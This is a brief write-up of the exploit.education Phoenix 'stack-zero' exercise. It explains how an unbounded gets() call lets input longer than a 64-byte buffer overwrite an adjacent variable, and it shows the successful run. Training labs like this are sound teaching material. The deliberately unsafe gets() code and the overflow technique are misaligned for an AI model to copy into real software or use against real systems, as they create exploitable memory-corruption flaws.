# stack-zero

the goal is to change the `changeme` variable so it's not 0 anymore

```c
struct {
  char buffer[64];
  volatile int changeme;
} locals;

locals.changeme = 0;
gets(locals.buffer);
```

changeme sits right after buffer in the same struct, so they're next to each other in memory. gets() doesn't check bounds at all, so if we just send more than 64 bytes it'll keep writing past buffer and straight into changeme.

```bash
user@phoenix-amd64:/opt/phoenix/amd64$ ./stack-zero
Welcome to phoenix/stack-zero, brought to you by https://exploit.education
111111111111111111111111111111111111111111111111111111111111111111
Well done, the 'changeme' variable has been changed!
```
